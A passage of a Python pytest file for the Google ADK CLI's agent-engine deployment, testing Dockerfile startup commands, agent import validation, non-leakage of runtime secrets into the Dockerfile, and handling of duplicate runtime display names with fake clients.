  ]
  if expect_omit_warning:
    assert any(call.kwargs.get("fg") == "yellow" for call in matching_warnings)
  else:
    assert not [
        call
        for call in mocked_secho.call_args_list
        if call.args
        and "Omitting startup agent import validation" in call.args[0]
    ]


def _evict_staged_agent_modules(
    app_name: str,
    staged_agents_dir: Path,
    prior_modules: set[str] | None = None,
) -> None:
  prefix = f"{app_name}."
  if prior_modules is None:
    for mod_name in list(sys.modules):
      if mod_name == app_name or mod_name.startswith(prefix):
        sys.modules.pop(mod_name, None)
    importlib.invalidate_caches()
    return
  resolved_agents_dir = staged_agents_dir.resolve()
  for mod_name in list(sys.modules):
    if mod_name == app_name or mod_name.startswith(prefix):
      sys.modules.pop(mod_name, None)
      continue
    if mod_name in prior_modules:
      continue
    mod = sys.modules.get(mod_name)
    mod_file = getattr(mod, "__file__", None)
    if not mod_file:
      continue
    try:
      if Path(mod_file).resolve().is_relative_to(resolved_agents_dir):
        sys.modules.pop(mod_name, None)
    except OSError:
      pass
  importlib.invalidate_caches()


def _run_rendered_startup_cmd(
    dockerfile_content: str,
    app_name: str,
    staged_agents_dir: Path,
    *,
    env: dict[str, str] | None = None,
    requests: list[dict[str, Any]] | None = None,
) -> tuple[
    list[str],
    subprocess.CompletedProcess[str],
    dict[str, Any] | None,
]:
  """Parses the Dockerfile CMD and runs it in-process against stubbed uvicorn."""
  from google.adk.cli import fast_api
  import google.auth
  import uvicorn

  run_lines_with_loader = [
      line
      for line in dockerfile_content.splitlines()
      if line.startswith("RUN ") and "AgentLoader" in line
  ]
  assert not run_lines_with_loader
  cmd_lines = [
      line
      for line in dockerfile_content.splitlines()
      if line.startswith("CMD [")
  ]
  assert len(cmd_lines) == 1
  argv = json.loads(cmd_lines[0][len("CMD ") :])
  assert argv[:2] == ["python", "-c"]
  assert argv[3] == "adk"
  assert argv[4] == "api_server"
  assert argv[-1] == "/app/agents"
  expected_cmd = _dockerfile_template._render_start_command(
      app_name, argv[3:], validate_agent_import=True
  )
  assert cmd_lines[0] == expected_cmd

  rewritten_argv: list[str] = []
  for arg in argv:
    updated = arg.replace("/app/agents", staged_agents_dir.as_posix())
    if updated.startswith("--session_service_uri=agentengine://"):
      updated = "--session_service_uri=memory://"
    elif updated.startswith("--memory_service_uri=agentengine://"):
      updated = "--memory_service_uri=memory://"
    rewritten_argv.append(updated)

  proc_env = dict(env) if env is not None else dict(os.environ)
  for line in dockerfile_content.splitlines():
    if line.startswith("ENV GOOGLE_"):
      key, _, raw_val = line[len("ENV ") :].partition("=")
      proc_env.setdefault(key.strip(), raw_val.strip().strip('"'))

  probe: dict[str, Any] | None = None

  def _fake_server_run(self: uvicorn.Server) -> None:
    nonlocal probe
    responses = []
    if requests:
      from fastapi.testclient import TestClient

      with TestClient(self.config.app) as client:
        for req in requests:
          resp = client.request(
              req["method"], req["path"], json=req.get("json")
          )
          responses.append(
              {"status_code": resp.status_code, "body": resp.json()}
          )
    probe = {
        "server_started": True,
        "sys_argv": list(sys.argv),
        "env": dict(os.environ),
        "responses": responses,
    }

  saved_argv = list(sys.argv)
  saved_env = dict(os.environ)
  saved_cwd = os.getcwd()
  saved_sys_path = list(sys.path)
  orig_get_fast_api_app = fast_api.get_fast_api_app
  orig_auth_default = google.auth.default
  orig_configure_logging = uvicorn.Config.configure_logging
  orig_server_run = uvicorn.Server.run
  root_logger = logging.getLogger()
  saved_root_level = root_logger.level
  saved_root_handlers = list(root_logger.handlers)
  adk_logger = logging.getLogger("google_adk")
  saved_adk_level = adk_logger.level

  stdout_buf = io.StringIO()
  stderr_buf = io.StringIO()
  returncode = 0

  _evict_staged_agent_modules(app_name, staged_agents_dir)
  prior_modules = set(sys.modules)
  try:
    os.environ.clear()
    os.environ.update(proc_env)
    os.chdir(staged_agents_dir.parent)
    sys.argv = ["-c", *rewritten_argv[3:]]
    google.auth.default = lambda *a, **k: (
        object(),
        os.environ.get("GOOGLE_CLOUD_PROJECT", "my-gcp-project"),
    )
    # Prevent uvicorn's dictConfig from closing pytest-captured streams.
    uvicorn.Config.configure_logging = lambda self: None
    uvicorn.Server.run = _fake_server_run
    with (
        contextlib.redirect_stdout(stdout_buf),
        contextlib.redirect_stderr(stderr_buf),
    ):
      try:
        exec(
            compile(rewritten_argv[2], "<cmd>", "exec"),
            {"__name__": "__main__"},
        )
      except SystemExit as exc:
        if exc.code is None:
          returncode = 0
        elif isinstance(exc.code, int):
          returncode = exc.code
        else:
          stderr_buf.write(f"{exc.code}\n")
          returncode = 1
      except Exception:
        traceback.print_exc(file=stderr_buf)
        returncode = 1
  finally:
    fast_api.get_fast_api_app = orig_get_fast_api_app
    google.auth.default = orig_auth_default
    uvicorn.Config.configure_logging = orig_configure_logging
    uvicorn.Server.run = orig_server_run
    sys.argv = saved_argv
    sys.path[:] = saved_sys_path
    os.chdir(saved_cwd)
    os.environ.clear()
    os.environ.update(saved_env)
    root_logger.setLevel(saved_root_level)
    root_logger.handlers = saved_root_handlers
    adk_logger.setLevel(saved_adk_level)
    _evict_staged_agent_modules(app_name, staged_agents_dir, prior_modules)

  proc = subprocess.CompletedProcess(
      args=rewritten_argv,
      returncode=returncode,
      stdout=stdout_buf.getvalue(),
      stderr=stderr_buf.getvalue(),
  )
  return argv, proc, probe


def _deploy_and_run_agent_import_check(
    monkeypatch: pytest.MonkeyPatch,
    agent_src_dir: Path,
    tmp_dir: Path,
    *,
    adk_version: str = "2.14.0",
    env: dict[str, str] | None = None,
    requests: list[dict[str, Any]] | None = None,
) -> tuple[
    str,
    list[str],
    subprocess.CompletedProcess[str],
    dict[str, Any] | None,
]:
  """Deploys to fake Agent Engine and runs the rendered Dockerfile startup CMD."""
  with monkeypatch.context() as mp:
    mp.setattr(shutil, "rmtree", _Recorder())
    captured: list[dict[str, Any]] = []
    recording_agentplatform = _make_recording_agentplatform(captured)
    mp.setitem(sys.modules, "agentplatform", recording_agentplatform)
    mp.setattr(
        "src.google.adk.dependencies._agentplatform.agentplatform",
        recording_agentplatform,
    )

    cli_deploy.to_agent_engine(
        agent_folder=str(agent_src_dir),
        temp_folder=tmp_dir.name,
        project="my-gcp-project",
        region="us-central1",
        adk_version=adk_version,
        skip_agent_import_validation=False,
    )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  argv, proc, probe = _run_rendered_startup_cmd(
      dockerfile_content,
      agent_src_dir.name,
      tmp_dir / "agents",
      env=env,
      requests=requests,
  )
  return argv[2], argv, proc, probe


def test_to_agent_engine_cold_start_loads_agent_once_across_startup_and_requests(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
  """Cold start preloads the agent once on get_fast_api_app's AgentLoader and serves requests without reloading."""
  counter_file = tmp_path / "load_count.txt"
  pkg_dir = tmp_path / "single_load_agent"
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text("from . import agent\n")
  (pkg_dir / "agent.py").write_text(
      "from pathlib import Path\n"
      "from google.adk.agents.base_agent import BaseAgent\n"
      f"_COUNTER = Path({counter_file.as_posix()!r})\n"
      "def _record_load() -> BaseAgent:\n"
      "  prev = int(_COUNTER.read_text()) if _COUNTER.is_file() else 0\n"
      "  _COUNTER.write_text(str(prev + 1))\n"
      "  return BaseAgent(name='single_load_agent')\n"
      "root_agent = _record_load()\n"
  )
  tmp_dir = tmp_path / "tmp"

  _, argv, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch,
      pkg_dir,
      tmp_dir,
      adk_version="2.14.0",
      requests=[
          {
              "method": "POST",
              "path": "/api/reasoning_engine",
              "json": {
                  "class_method": "async_create_session",
                  "input": {"user_id": "u1"},
              },
          },
          {
              "method": "POST",
              "path": "/api/reasoning_engine",
              "json": {
                  "class_method": "async_list_sessions",
                  "input": {"user_id": "u1"},
              },
          },
          {
              "method": "POST",
              "path": "/apps/single_load_agent/users/u1/sessions",
              "json": {},
          },
      ],
  )

  assert proc.returncode == 0, proc.stderr
  assert probe is not None
  assert probe["server_started"] is True
  assert [r["status_code"] for r in probe["responses"]] == [200, 200, 200]
  assert "id" in probe["responses"][0]["body"]["output"]
  load_count = int(counter_file.read_text())
  assert load_count == 1
  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert "execvpe" not in dockerfile_content
  assert "--gemini_enterprise_app_name=single_load_agent" in argv


@pytest.mark.parametrize(
    "export_content",
    [
        _VALID_BASE_AGENT_EXPORT,
        _VALID_WORKFLOW_NODE_EXPORT,
        _VALID_APP_EXPORT,
    ],
)
def test_to_agent_engine_agent_import_check_supports_init_only_package(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    export_content: str,
) -> None:
  """An __init__.py-only package defining a valid BaseAgent, BaseNode, or App passes startup preload."""
  pkg_dir = tmp_path / "init_only_agent"
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text(export_content)
  tmp_dir = tmp_path / "tmp"

  rendered_code, argv, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_dir
  )

  assert 'loader.load_agent("init_only_agent")' in rendered_code
  assert not (tmp_dir / "agents" / "init_only_agent" / "agent.py").exists()
  assert proc.returncode == 0, proc.stderr
  assert probe is not None
  assert probe["server_started"] is True
  assert probe["sys_argv"][:2] == ["adk", "api_server"]
  assert len(probe["sys_argv"]) == len(argv[3:])


def test_to_agent_engine_agent_import_check_fails_on_broken_init_only_package(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
  """An __init__.py-only package with a broken import fails before uvicorn starts."""
  pkg_dir = tmp_path / "broken_init_agent"
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text(
      "import nonexistent_pkg_xyz\n" + _VALID_BASE_AGENT_EXPORT
  )

  rendered_code, _, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_path / "tmp"
  )

  assert 'loader.load_agent("broken_init_agent")' in rendered_code
  assert proc.returncode != 0
  assert "ModuleNotFoundError" in proc.stderr
  assert "No module named 'nonexistent_pkg_xyz'" in proc.stderr
  assert probe is None


def test_to_agent_engine_agent_import_check_fails_when_init_only_lacks_exports(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
  """An __init__.py-only package without root_agent or app fails before uvicorn starts."""
  pkg_dir = tmp_path / "empty_init_agent"
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text("HELPER = 1\n")

  rendered_code, _, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_path / "tmp"
  )

  assert 'loader.load_agent("empty_init_agent")' in rendered_code
  assert proc.returncode != 0
  assert "No root_agent found for 'empty_init_agent'" in proc.stderr
  assert probe is None


@pytest.mark.parametrize(
    "init_content,agent_py_content",
    [
        ("", _VALID_BASE_AGENT_EXPORT),
        ("", _VALID_WORKFLOW_NODE_EXPORT),
        ("", _VALID_APP_EXPORT),
        ("from . import agent\n", _VALID_BASE_AGENT_EXPORT),
        ("from . import agent\n", _VALID_WORKFLOW_NODE_EXPORT),
        ("from . import agent\n", _VALID_APP_EXPORT),
    ],
)
def test_to_agent_engine_agent_import_check_supports_agent_submodule_layouts(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    init_content: str,
    agent_py_content: str,
) -> None:
  """A package defining a valid BaseAgent, BaseNode, or App in agent.py passes startup preload."""
  pkg_dir = tmp_path / "submod_agent"
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text(init_content)
  (pkg_dir / "agent.py").write_text(agent_py_content)

  rendered_code, argv, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_path / "tmp"
  )

  assert 'loader.load_agent("submod_agent")' in rendered_code
  assert proc.returncode == 0, proc.stderr
  assert probe is not None
  assert probe["server_started"] is True
  assert len(probe["sys_argv"]) == len(argv[3:])


@pytest.mark.parametrize(
    "init_content",
    [
        "",
        "from . import agent\n",
    ],
)
def test_to_agent_engine_agent_import_check_fails_on_broken_agent_submodule(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    init_content: str,
) -> None:
  """An agent.py submodule with a broken import fails before uvicorn starts."""
  pkg_dir = tmp_path / "broken_submod_agent"
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text(init_content)
  (pkg_dir / "agent.py").write_text(
      "import missing_shared_lib\n" + _VALID_BASE_AGENT_EXPORT
  )

  rendered_code, _, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_path / "tmp"
  )

  assert 'loader.load_agent("broken_submod_agent")' in rendered_code
  assert proc.returncode != 0
  assert "ModuleNotFoundError" in proc.stderr
  assert "No module named 'missing_shared_lib'" in proc.stderr
  assert probe is None


@pytest.mark.parametrize("has_init_py", [False, True])
def test_to_agent_engine_agent_import_check_passes_for_yaml_agent(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    has_init_py: bool,
) -> None:
  """A YAML config agent (with or without __init__.py) emits and passes startup preload."""
  app_name = "yaml_with_init" if has_init_py else "yaml_only_agent"
  pkg_dir = tmp_path / app_name
  pkg_dir.mkdir()
  if has_init_py:
    (pkg_dir / "__init__.py").write_text("")
  (pkg_dir / "root_agent.yaml").write_text(
      "agent_class: LlmAgent\n"
      f"name: {app_name}\n"
      "model: gemini-2.5-flash\n"
      "instruction: Test YAML agent.\n"
  )

  rendered_code, argv, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_path / "tmp"
  )

  assert f'loader.load_agent("{app_name}")' in rendered_code
  assert proc.returncode == 0, proc.stderr
  assert probe is not None
  assert probe["server_started"] is True
  assert len(probe["sys_argv"]) == len(argv[3:])


def test_to_agent_engine_agent_import_check_fails_on_invalid_yaml_config_agent(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
  """An invalid root_agent.yaml config agent fails startup preload before uvicorn starts."""
  pkg_dir = tmp_path / "broken_yaml_agent"
  pkg_dir.mkdir()
  (pkg_dir / "root_agent.yaml").write_text(
      "not_exist_field: broken\n"
      "model: gemini-2.5-flash\n"
      "instruction: Invalid YAML config.\n"
  )

  rendered_code, _, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_path / "tmp"
  )

  assert 'loader.load_agent("broken_yaml_agent")' in rendered_code
  assert proc.returncode != 0
  assert "root_agent.yaml" in proc.stderr
  assert probe is None


@pytest.mark.parametrize("adk_version", ["2.0.0", "2.14.0"])
@pytest.mark.parametrize(
    "invalid_app_name",
    [
        "my-agent",
        "my.agent",
    ],
)
def test_to_agent_engine_agent_import_check_rejects_invalid_agent_names(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    adk_version: str,
    invalid_app_name: str,
) -> None:
  """Agent names allowed by _validate_app_name but rejected by AgentLoader fail before uvicorn starts."""
  pkg_dir = tmp_path / invalid_app_name
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text(_VALID_BASE_AGENT_EXPORT)
  (pkg_dir / "agent.py").write_text(_VALID_BASE_AGENT_EXPORT)

  rendered_code, _, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_path / "tmp", adk_version=adk_version
  )

  assert proc.returncode != 0
  assert "Invalid agent name" in proc.stderr
  assert probe is None
  assert f'loader.load_agent("{invalid_app_name}")' in rendered_code


@pytest.mark.parametrize(
    "target_file,export_content,expected_error",
    [
        (
            "__init__.py",
            "root_agent = 'not_a_base_agent'\n",
            "is not a BaseAgent",
        ),
        ("__init__.py", "root_agent = 123\n", "is not a BaseAgent"),
        ("__init__.py", "app = 'not_an_app'\n", "No root_agent found"),
        ("agent.py", "root_agent = 'not_a_base_agent'\n", "is not a BaseAgent"),
        ("agent.py", "root_agent = 123\n", "is not a BaseAgent"),
        ("agent.py", "app = 'not_an_app'\n", "No root_agent found"),
    ],
)
def test_to_agent_engine_agent_import_check_rejects_invalid_export_types(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    target_file: str,
    export_content: str,
    expected_error: str,
) -> None:
  """Non-BaseAgent root_agent or non-App app exports fail before uvicorn starts."""
  pkg_dir = tmp_path / "invalid_export_agent"
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text("")
  (pkg_dir / target_file).write_text(export_content)

  rendered_code, _, proc, probe = _deploy_and_run_agent_import_check(
      monkeypatch, pkg_dir, tmp_path / "tmp"
  )

  assert proc.returncode != 0
  assert expected_error in proc.stderr
  assert probe is None
  assert 'loader.load_agent("invalid_export_agent")' in rendered_code


def test_to_agent_engine_startup_import_check_supports_runtime_env_vars_without_dockerfile_leak(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
  """Agents reading runtime env_vars at import time preload once and serve requests without leaking secrets to Dockerfile."""
  counter_file = tmp_path / "env_load_count.txt"
  pkg_dir = tmp_path / "env_dependent_agent"
  pkg_dir.mkdir()
  (pkg_dir / "__init__.py").write_text("from . import agent\n")
  (pkg_dir / "agent.py").write_text(
      "import os\n"
      "from pathlib import Path\n"
      f"_COUNTER = Path({counter_file.as_posix()!r})\n"
      "_COUNTER.write_text("
      "str((int(_COUNTER.read_text()) if _COUNTER.is_file() else 0) + 1))\n"
      'SECRET = os.environ["MY_RUNTIME_SECRET"]\n'
      + _VALID_BASE_AGENT_EXPORT
  )
  (pkg_dir / ".env").write_text("MY_RUNTIME_SECRET=top-secret-value\n")
  (pkg_dir / ".gitignore").write_text(".env\n")
  tmp_dir = tmp_path / "tmp"

  captured: list[dict[str, Any]] = []
  with monkeypatch.context() as mp:
    mp.setattr(shutil, "rmtree", _Recorder())
    recording_agentplatform = _make_recording_agentplatform(captured)
    mp.setitem(sys.modules, "agentplatform", recording_agentplatform)
    mp.setattr(
        "src.google.adk.dependencies._agentplatform.agentplatform",
        recording_agentplatform,
    )
    cli_deploy.to_agent_engine(
        agent_folder=str(pkg_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="2.14.0",
        skip_agent_import_validation=False,
    )

  assert not (tmp_dir / "agents" / "env_dependent_agent" / ".env").exists()
  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert "MY_RUNTIME_SECRET" not in dockerfile_content
  assert "top-secret-value" not in dockerfile_content
  assert "execvpe" not in dockerfile_content
  assert captured[0]["env_vars"]["MY_RUNTIME_SECRET"] == "top-secret-value"

  clean_env = {k: v for k, v in os.environ.items() if k != "MY_RUNTIME_SECRET"}
  _, missing_env_proc, missing_probe = _run_rendered_startup_cmd(
      dockerfile_content,
      "env_dependent_agent",
      tmp_dir / "agents",
      env=clean_env,
  )
  assert missing_env_proc.returncode != 0
  assert "KeyError" in missing_env_proc.stderr
  assert "MY_RUNTIME_SECRET" in missing_env_proc.stderr
  assert missing_probe is None

  counter_file.unlink(missing_ok=True)
  runtime_env = {**clean_env, **captured[0]["env_vars"]}
  _, runtime_proc, runtime_probe = _run_rendered_startup_cmd(
      dockerfile_content,
      "env_dependent_agent",
      tmp_dir / "agents",
      env=runtime_env,
      requests=[{
          "method": "POST",
          "path": "/api/reasoning_engine",
          "json": {
              "class_method": "async_create_session",
              "input": {"user_id": "u1"},
          },
      }],
  )
  assert runtime_proc.returncode == 0, runtime_proc.stderr
  assert runtime_probe is not None
  assert runtime_probe["server_started"] is True
  assert runtime_probe["env"]["MY_RUNTIME_SECRET"] == "top-secret-value"
  assert runtime_probe["responses"][0]["status_code"] == 200
  assert int(counter_file.read_text()) == 1


@pytest.mark.parametrize(
    "extra_flags,expected_skip",
    [
        ([], False),
        (["--validate-agent-import"], False),
        (["--no-validate-agent-import"], True),
        (["--skip-agent-import-validation"], True),
    ],
)
def test_cli_deploy_agent_engine_import_validation_flags(
    tmp_path: Path,
    extra_flags: List[str],
    expected_skip: bool,
) -> None:
  """CLI validates agent imports by default and honors opt-in/opt-out flags."""
  agent_path = tmp_path / "my_agent"
  agent_path.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    result = runner.invoke(
        cli_tools_click.main,
        ["deploy", "agent_engine", *extra_flags, str(agent_path)],
        catch_exceptions=False,
    )

  assert result.exit_code == 0
  mock_to_agent_engine.assert_called_once()
  assert (
      mock_to_agent_engine.call_args.kwargs["skip_agent_import_validation"]
      is expected_skip
  )


def test_cli_deploy_agent_engine_rejects_conflicting_import_validation_flags(
    tmp_path: Path,
) -> None:
  """Passing both --validate-agent-import and --skip-agent-import-validation fails."""
  agent_path = tmp_path / "my_agent"
  agent_path.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "agent_engine",
            "--validate-agent-import",
            "--skip-agent-import-validation",
            str(agent_path),
        ],
    )

  assert result.exit_code != 0
  assert (
      "Do not pass both --validate-agent-import and"
      " --skip-agent-import-validation."
      in result.output
  )
  mock_to_agent_engine.assert_not_called()


def _make_runtime_entry(
    name: str,
    update_time: str = "2026-11-09T00:00:00Z",
) -> Any:
  """Builds a fake runtime list item with `api_resource.name` and `update_time`."""
  return types.SimpleNamespace(
      api_resource=types.SimpleNamespace(name=name, update_time=update_time)
  )


def _install_fake_runtimes_client(
    monkeypatch: pytest.MonkeyPatch,
    *,
    existing: Optional[List[Any]] = None,
    list_error: Optional[Exception] = None,
    update_error: Optional[Exception] = None,
) -> Dict[str, List[Any]]:
  """Installs a fake `agentplatform.Client` that records list/create/update/delete calls."""
  calls: Dict[str, List[Any]] = {
      "list": [],
      "create": [],
      "update": [],
      "delete": [],
  }
  fake_agentplatform = types.ModuleType("agentplatform")

  class _FakeRuntimes:
    """Fake runtimes client."""

    def list(self, *, config: Optional[Dict[str, Any]] = None) -> List[Any]:
      calls["list"].append(config)
      if list_error is not None:
        raise list_error
      return list(existing or [])

    def create(self, **kwargs: Any) -> Any:
      calls["create"].append(kwargs)
      return _make_runtime_entry(
          "projects/p/locations/l/reasoningEngines/newly-created"
      )

    def update(self, *, name: str, config: Dict[str, Any]) -> None:
      calls["update"].append((name, config))
      if update_error is not None:
        raise update_error

    def delete(self, *, name: str) -> None:
      calls["delete"].append(name)

  class _FakeAgentPlatformClient:
    """Fake Agent Platform client."""

    def __init__(self, *args: Any, **kwargs: Any) -> None:
      del args, kwargs
      self.runtimes = _FakeRuntimes()

  fake_agentplatform.Client = _FakeAgentPlatformClient
  monkeypatch.setitem(sys.modules, "agentplatform", fake_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      fake_agentplatform,
  )
  return calls


# pylint: disable=redefined-outer-name
def test_to_agent_engine_no_existing_match_creates_without_warning(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """When no runtime shares the display name, create runs without a duplicate warning."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  calls = _install_fake_runtimes_client(monkeypatch, existing=[])
  src_dir = agent_dir(False, False)

  with mock.patch("click.secho") as mocked_secho:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        display_name='My "Quoted" Agent',
        adk_version="1.2.0",
    )

  assert calls["list"] == [{"filter": 'display_name="My \\"Quoted\\" Agent"'}]
  assert len(calls["create"]) == 1
  assert (
      calls["update"][0][0]
      == "projects/p/locations/l/reasoningEngines/newly-created"
  )
  warnings_printed = [
      c.args[0]
      for c in mocked_secho.call_args_list
      if c.args and "WARNING:" in str(c.args[0])
  ]
  assert not warnings_printed


def test_to_agent_engine_warns_when_duplicate_display_name_exists(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """Without --update_if_exists, an existing same-name runtime triggers a stderr warning and still creates."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  existing_name = (
      "projects/my-gcp-project/locations/us-central1/reasoningEngines/111"
  )
  calls = _install_fake_runtimes_client(
      monkeypatch,
      existing=[_make_runtime_entry(existing_name, "2026-11-08T12:00:00Z")],
  )
  src_dir = agent_dir(False, False)

  with mock.patch("click.secho") as mocked_secho:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        display_name="My Test Agent",
        adk_version="1.2.0",
    )

  assert len(calls["create"]) == 1
  assert (
      calls["update"][0][0]
      == "projects/p/locations/l/reasoningEngines/newly-created"
  )
  warning_calls = [
      c
      for c in mocked_secho.call_args_list
      if c.args and "WARNING:" in str(c.args[0])
  ]
  assert len(warning_calls) == 1
  warning_text = warning_calls[0].args[0]
  assert existing_name in warning_text
  assert "2026-11-08T12:00:00Z" in warning_text
  assert "re-run with --agent_engine_id=<ID>" in warning_text
  assert "or --update_if_exists" not in warning_text
  assert (
      "--update_if_exists only works once extra duplicates are deleted down to"
      " a single instance"
      in warning_text
  )
  assert warning_calls[0].kwargs.get("err")


def test_to_agent_engine_update_if_exists_updates_single_match_in_place(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """With update_if_exists=True and exactly one match, update runs on that match without create."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  existing_name = (
      "projects/my-gcp-project/locations/us-central1/reasoningEngines/111"
  )
  calls = _install_fake_runtimes_client(
      monkeypatch,
      existing=[_make_runtime_entry(existing_name)],
  )
  src_dir = agent_dir(False, False)

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      display_name="My Test Agent",
      adk_version="1.2.0",
      update_if_exists=True,
  )

  assert not calls["create"]
  assert len(calls["update"]) == 1
  assert calls["update"][0][0] == existing_name


def test_to_agent_engine_update_if_exists_creates_when_no_match(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """With update_if_exists=True and zero matches, a new runtime is created."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  calls = _install_fake_runtimes_client(monkeypatch, existing=[])
  src_dir = agent_dir(False, False)

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      display_name="My Test Agent",
      adk_version="1.2.0",
      update_if_exists=True,
  )

  assert len(calls["create"]) == 1
  assert (
      calls["update"][0][0]
      == "projects/p/locations/l/reasoningEngines/newly-created"
  )


def test_to_agent_engine_update_if_exists_fails_on_ambiguous_matches(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """With update_if_exists=True and multiple matches, ClickException lists candidates without creating."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  first = "projects/my-gcp-project/locations/us-central1/reasoningEngines/111"
  second = "projects/my-gcp-project/locations/us-central1/reasoningEngines/222"
  calls = _install_fake_runtimes_client(
      monkeypatch,
      existing=[_make_runtime_entry(first), _make_runtime_entry(second)],
  )
  src_dir = agent_dir(False, False)

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        display_name="My Test Agent",
        adk_version="1.2.0",
        update_if_exists=True,
    )

  message = str(exc_info.value)
  assert "2 Agent Runtimes" in message
  assert first in message
  assert second in message
  assert "--agent_engine_id" in message
  assert "replace --update_if_exists with --agent_engine_id" in message
  assert not calls["create"]
  assert not calls["update"]


def test_to_agent_engine_update_if_exists_fails_in_express_mode(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """With update_if_exists=True in Express Mode, ClickException is raised before create."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(stdout="\n"),
  )
  calls = _install_fake_runtimes_client(monkeypatch)
  src_dir = agent_dir(False, False)

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        api_key="fake-api-key",
        project=None,
        region=None,
        display_name="My Test Agent",
        adk_version="1.2.0",
        update_if_exists=True,
    )

  message = str(exc_info.value)
  assert "Express Mode" in message
  assert "replace --update_if_exists with --agent_engine_id" in message
  assert not calls["list"]
  assert not calls["create"]
  assert not calls["update"]
  assert not (src_dir.parent / "tmp" / "Dockerfile").exists()


def test_to_agent_engine_update_if_exists_fails_when_list_raises(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """With update_if_exists=True, runtimes.list failure raises instead of silently creating."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  calls = _install_fake_runtimes_client(
      monkeypatch,
      list_error=RuntimeError("IAM permission denied"),
  )
  src_dir = agent_dir(False, False)

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        display_name="My Test Agent",
        adk_version="1.2.0",
        update_if_exists=True,
    )

  assert "IAM permission denied" in str(exc_info.value)
  assert len(calls["list"]) == 1
  assert not calls["create"]
  assert not calls["update"]
  assert not (src_dir.parent / "tmp" / "Dockerfile").exists()


def test_find_runtimes_by_display_name_empty_display_name() -> None:
  """Empty display_name returns [] by default and raises when strict."""
  client = mock.Mock()
  # pylint: disable=protected-access
  assert not cli_deploy._find_runtimes_by_display_name(client, "")
  with pytest.raises(click.ClickException, match="non-empty display name"):
    cli_deploy._find_runtimes_by_display_name(client, "", raise_on_error=True)
  # pylint: enable=protected-access
  client.runtimes.list.assert_not_called()


